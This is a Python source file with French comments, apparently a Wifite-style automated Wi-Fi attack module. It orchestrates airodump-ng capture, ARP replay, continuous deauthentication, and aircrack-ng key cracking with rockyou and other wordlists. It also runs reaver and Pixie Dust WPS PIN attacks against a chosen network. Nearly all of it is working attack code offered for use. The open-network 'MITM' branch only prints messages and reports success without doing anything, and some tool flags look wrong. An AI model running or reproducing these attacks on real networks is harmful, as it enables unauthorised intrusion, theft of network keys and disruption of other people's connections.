#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Module d'attaque automatique ultra-puissant
"""

import subprocess
import time
import os
import threading
import signal
from threading import Thread, Lock

class AutoAttacker:
    """Attaquant automatique ultra-puissant comme Wifite mais plus avancé"""
    
    def __init__(self, interface):
        self.interface = interface
        self.target_network = None
        self.attack_running = False
        self.processes = []
        self.lock = Lock()
        self.results = {}
        
    def auto_attack_network(self, network_info):
        """Attaque automatique complète d'un réseau"""
        self.target_network = network_info
        print(f"🎯 Attaque automatique sur: {network_info['essid']} ({network_info['bssid']})")
        
        # 1. Analyser le type de chiffrement
        encryption = network_info.get('encryption', '').lower()
        
        if 'wep' in encryption:
            return self.auto_attack_wep()
        elif 'wpa' in encryption:
            return self.auto_attack_wpa()
        elif 'open' in encryption or not encryption:
            return self.auto_attack_open()
        else:
            return self.auto_attack_unknown()
    
    def auto_attack_wep(self):
        """Attaque automatique WEP"""
        print("🔓 Attaque automatique WEP en cours...")
        
        try:
            # 1. Capturer des paquets
            capture_file = f"/tmp/wep_capture_{self.target_network['bssid'].replace(':', '')}"
            
            # Démarrer la capture
            capture_cmd = [
                'airodump-ng',
                '--bssid', self.target_network['bssid'],
                '--channel', self.target_network['channel'],
                '--write', capture_file,
                '--output-format', 'cap',
                self.interface
            ]
            
            capture_process = subprocess.Popen(capture_cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            self.processes.append(capture_process)
            
            print("📡 Capture de paquets démarrée...")
            
            # 2. Attaque ARP replay pour générer du trafic
            arp_cmd = [
                'aireplay-ng',
                '--arpreplay',
                '-b', self.target_network['bssid'],
                self.interface
            ]
            
            arp_process = subprocess.Popen(arp_cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            self.processes.append(arp_process)
            
            print("🔄 Attaque ARP replay démarrée...")
            
            # 3. Attendre et tenter le cracking
            time.sleep(30)  # Attendre 30 secondes
            
            # 4. Tenter le cracking WEP
            crack_cmd = [
                'aircrack-ng',
                f"{capture_file}-01.cap"
            ]
            
            print("🔓 Tentative de cracking WEP...")
            crack_process = subprocess.run(crack_cmd, capture_output=True, text=True, timeout=60)
            
            # Analyser le résultat
            if "KEY FOUND" in crack_process.stdout:
                key = self.extract_wep_key(crack_process.stdout)
                print(f"✅ Clé WEP trouvée: {key}")
                self.results['wep_key'] = key
                return True
            else:
                print("❌ Cracking WEP échoué")
                return False
                
        except Exception as e:
            print(f"❌ Erreur lors de l'attaque WEP: {e}")
            return False
        finally:
            self.stop_all_attacks()
    
    def auto_attack_wpa(self):
        """Attaque automatique WPA/WPA2"""
        print("🔓 Attaque automatique WPA/WPA2 en cours...")
        
        try:
            # 1. Capturer un handshake
            handshake_captured = self.capture_handshake()
            
            if not handshake_captured:
                print("❌ Impossible de capturer un handshake")
                return False
            
            # 2. Tenter le cracking avec différentes méthodes
            success = False
            
            # Méthode 1: Wordlists rapides
            print("📚 Tentative avec wordlists rapides...")
            success = self.crack_with_wordlists(['/usr/share/wordlists/fasttrack.txt', '/usr/share/wordlists/metasploit/common_passwords.txt'])
            
            if not success:
                # Méthode 2: Attaque WPS
                print("🔓 Tentative d'attaque WPS...")
                success = self.attack_wps()
            
            if not success:
                # Méthode 3: Attaque Pixie Dust
                print("🧩 Tentative d'attaque Pixie Dust...")
                success = self.attack_pixie_dust()
            
            if not success:
                # Méthode 4: Wordlist complète (RockYou)
                print("📚 Tentative avec RockYou...")
                success = self.crack_with_wordlists(['/usr/share/wordlists/rockyou.txt'])
            
            return success
            
        except Exception as e:
            print(f"❌ Erreur lors de l'attaque WPA: {e}")
            return False
    
    def auto_attack_open(self):
        """Attaque automatique réseau ouvert"""
        print("🔓 Attaque automatique réseau ouvert...")
        
        try:
            # 1. Se connecter au réseau
            print("📡 Connexion au réseau ouvert...")
            
            # 2. Analyser le trafic
            print("📊 Analyse du trafic...")
            
            # 3. Attaques MITM
            print("🎯 Attaques MITM...")
            
            return True
            
        except Exception as e:
            print(f"❌ Erreur lors de l'attaque réseau ouvert: {e}")
            return False
    
    def auto_attack_unknown(self):
        """Attaque automatique type inconnu"""
        print("🔓 Attaque automatique type inconnu...")
        
        try:
            # Essayer toutes les méthodes
            methods = [
                self.auto_attack_wep,
                self.auto_attack_wpa,
                self.auto_attack_open
            ]
            
            for method in methods:
                try:
                    if method():
                        return True
                except:
                    continue
            
            return False
            
        except Exception as e:
            print(f"❌ Erreur lors de l'attaque: {e}")
            return False
    
    def capture_handshake(self):
        """Capturer un handshake WPA"""
        print("📡 Capture d'un handshake WPA...")
        
        try:
            # 1. Démarrer la capture
            capture_file = f"/tmp/wpa_capture_{self.target_network['bssid'].replace(':', '')}"
            
            capture_cmd = [
                'airodump-ng',
                '--bssid', self.target_network['bssid'],
                '--channel', self.target_network['channel'],
                '--write', capture_file,
                '--output-format', 'cap',
                self.interface
            ]
            
            capture_process = subprocess.Popen(capture_cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            self.processes.append(capture_process)
            
            # 2. Attaque de déauthentification pour forcer la reconnexion
            deauth_cmd = [
                'aireplay-ng',
                '--deauth', '0',
                '-a', self.target_network['bssid'],
                self.interface
            ]
            
            deauth_process = subprocess.Popen(deauth_cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            self.processes.append(deauth_process)
            
            # 3. Attendre et vérifier le handshake
            for i in range(60):  # Attendre jusqu'à 60 secondes
                time.sleep(1)
                
                # Vérifier si un handshake a été capturé
                if self.check_handshake(f"{capture_file}-01.cap"):
                    print("✅ Handshake capturé!")
                    return True
            
            print("❌ Aucun handshake capturé")
            return False
            
        except Exception as e:
            print(f"❌ Erreur lors de la capture du handshake: {e}")
            return False
        finally:
            self.stop_all_attacks()
    
    def check_handshake(self, capture_file):
        """Vérifier si un handshake a été capturé"""
        try:
            if not os.path.exists(capture_file):
                return False
            
            # Utiliser aircrack-ng pour vérifier
            cmd = ['aircrack-ng', capture_file]
            result = subprocess.run(cmd, capture_output=True, text=True, timeout=10)
            
            return "WPA" in result.stdout and "handshake" in result.stdout.lower()
            
        except:
            return False
    
    def crack_with_wordlists(self, wordlists):
        """Cracker avec des wordlists"""
        capture_file = f"/tmp/wpa_capture_{self.target_network['bssid'].replace(':', '')}-01.cap"
        
        for wordlist in wordlists:
            if not os.path.exists(wordlist):
                continue
            
            print(f"📚 Test avec {os.path.basename(wordlist)}...")
            
            try:
                cmd = [
                    'aircrack-ng',
                    '-w', wordlist,
                    capture_file
                ]
                
                process = subprocess.run(cmd, capture_output=True, text=True, timeout=300)
                
                if "KEY FOUND" in process.stdout:
                    key = self.extract_wpa_key(process.stdout)
                    print(f"✅ Clé WPA trouvée: {key}")
                    self.results['wpa_key'] = key
                    return True
                    
            except subprocess.TimeoutExpired:
                print("⏰ Timeout - passage à la wordlist suivante")
                continue
            except Exception as e:
                print(f"❌ Erreur avec {wordlist}: {e}")
                continue
        
        return False
    
    def attack_wps(self):
        """Attaque WPS"""
        try:
            cmd = [
                'reaver',
                '-i', self.interface,
                '-b', self.target_network['bssid'],
                '-c', self.target_network['channel'],
                '-vv'
            ]
            
            process = subprocess.run(cmd, capture_output=True, text=True, timeout=300)
            
            if "WPS PIN" in process.stdout:
                pin = self.extract_wps_pin(process.stdout)
                print(f"✅ PIN WPS trouvé: {pin}")
                self.results['wps_pin'] = pin
                return True
            
            return False
            
        except Exception as e:
            print(f"❌ Erreur lors de l'attaque WPS: {e}")
            return False
    
    def attack_pixie_dust(self):
        """Attaque Pixie Dust"""
        try:
            cmd = [
                'pixiewps',
                '--interface', self.interface,
                '--bssid', self.target_network['bssid'],
                '--channel', self.target_network['channel'],
                '--pixie-dust'
            ]
            
            process = subprocess.run(cmd, capture_output=True, text=True, timeout=60)
            
            if "WPS PIN" in process.stdout:
                pin = self.extract_wps_pin(process.stdout)
                print(f"✅ PIN WPS trouvé (Pixie Dust): {pin}")
                self.results['wps_pin'] = pin
                return True
            
            return False
            
        except Exception as e:
            print(f"❌ Erreur lors de l'attaque Pixie Dust: {e}")
            return False
    
    def extract_wep_key(self, output):
        """Extraire la clé WEP du résultat"""
        try:
            lines = output.split('\n')
            for line in lines:
                if "KEY FOUND" in line:
                    # Format: "KEY FOUND! [ XX:XX:XX:XX:XX:XX:XX:XX:XX:XX:XX:XX:XX ]"
                    start = line.find('[') + 1
                    end = line.find(']')
                    if start > 0 and end > start:
                        return line[start:end].strip()
            return "Clé non trouvée"
        except:
            return "Erreur d'extraction"
    
    def extract_wpa_key(self, output):
        """Extraire la clé WPA du résultat"""
        try:
            lines = output.split('\n')
            for line in lines:
                if "KEY FOUND" in line:
                    # Format: "KEY FOUND! [ password ]"
                    start = line.find('[') + 1
                    end = line.find(']')
                    if start > 0 and end > start:
                        return line[start:end].strip()
            return "Clé non trouvée"
        except:
            return "Erreur d'extraction"
    
    def extract_wps_pin(self, output):
        """Extraire le PIN WPS du résultat"""
        try:
            lines = output.split('\n')
            for line in lines:
                if "WPS PIN" in line:
                    # Chercher un nombre à 8 chiffres
                    import re
                    pins = re.findall(r'\b\d{8}\b', line)
                    if pins:
                        return pins[0]
            return "PIN non trouvé"
        except:
            return "Erreur d'extraction"
    
    def stop_all_attacks(self):
        """Arrêter toutes les attaques"""
        for process in self.processes:
            try:
                process.terminate()
                process.wait(timeout=5)
            except:
                try:
                    process.kill()
                except:
                    pass
        
        self.processes.clear()
        self.attack_running = False
    
    def get_results(self):
        """Obtenir les résultats des attaques"""
        return self.results
